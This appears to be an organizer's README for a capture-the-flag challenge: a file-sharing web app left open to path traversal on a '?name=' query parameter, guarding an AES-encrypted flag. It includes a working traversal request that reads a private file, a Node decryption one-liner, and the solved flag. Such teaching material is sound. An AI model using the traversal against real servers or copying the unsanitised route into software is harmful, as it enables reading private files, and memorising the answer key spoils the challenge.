# filedrop

A "share files instantly" app with path traversal (web) protecting an
AES-encrypted flag (crypto) — the traversal gets you the ciphertext, a
puzzle for the key gets you the plaintext.

Source: `../sites/14-filedrop/` — a SvelteKit + Tailwind app (see
`../DEPLOYMENT.md`); `data/shared/` and `data/private/` ship alongside
it there, not here.

## Running it

```bash
cd ../sites/14-filedrop
npm install   # from challenges/ root, first time
npm run build && node build/index.js
```

Run the built server from inside `sites/14-filedrop/` itself (not
elsewhere) — the file-serving route resolves `data/` relative to
`process.cwd()`.

## Deployment note

Uses `@sveltejs/adapter-node`, not `adapter-vercel`. The vulnerable
route builds its filesystem path from user input at request time, which
Vercel's build-time file-tracing can't statically detect and bundle —
on Vercel this would 404 in production even though it works locally,
since `data/` wouldn't be included in the deployed function at all.
Deploy this one somewhere with a real, always-present filesystem
instead (Render, a VM).

## A deliberate design note

`GET /files?name=<name>` takes the filename as a **query parameter**,
not a URL path segment. That's not arbitrary — `new URL(req.url)`
normalizes `..` dot-segments out of `pathname` before any app code ever
sees them (`new URL("http://x/a/../b").pathname === "/b"`), so a
path-segment version of this endpoint (`/files/<name>`) genuinely
wouldn't be exploitable the naive way. A query-string value is an opaque
string, not subject to that normalization — which is also exactly why
real-world path traversal in modern JS/Node apps very often shows up on
a `?file=`/`?name=`-style parameter rather than in the URL path itself.

## Solve path (verified against the built adapter-node server)

```
$ curl -s "http://localhost:3014/files?name=../private/secret.txt"
AES-256-CBC, base64(iv || ciphertext):
uhPfET6G+u26i5NihiW0zOTOs0g95760dbPyQ1DRLwrApD7rCl4m0mNzRiU49Gcs/8BKcYIx1N0tBnlYFSFdxg==
```

The key is never written down next to that file — it's
`SHA256("move bytes, not blame")`, the site's own motto, printed in
plain text on the homepage:

```
$ node -e "
const c=require('crypto');
const key=c.createHash('sha256').update('move bytes, not blame').digest();
const p=Buffer.from('uhPfET6G+u26i5NihiW0zOTOs0g95760dbPyQ1DRLwrApD7rCl4m0mNzRiU49Gcs/8BKcYIx1N0tBnlYFSFdxg==','base64');
const d=c.createDecipheriv('aes-256-cbc', key, p.subarray(0,16));
console.log(Buffer.concat([d.update(p.subarray(16)), d.final()]).toString())"
flag{p4th_travers4l_pl0s_4_l1ttle_c1pher}
```

## TODO (organizer)

- [ ] Deploy somewhere real, update `site_url` in the hub's `content.ts`
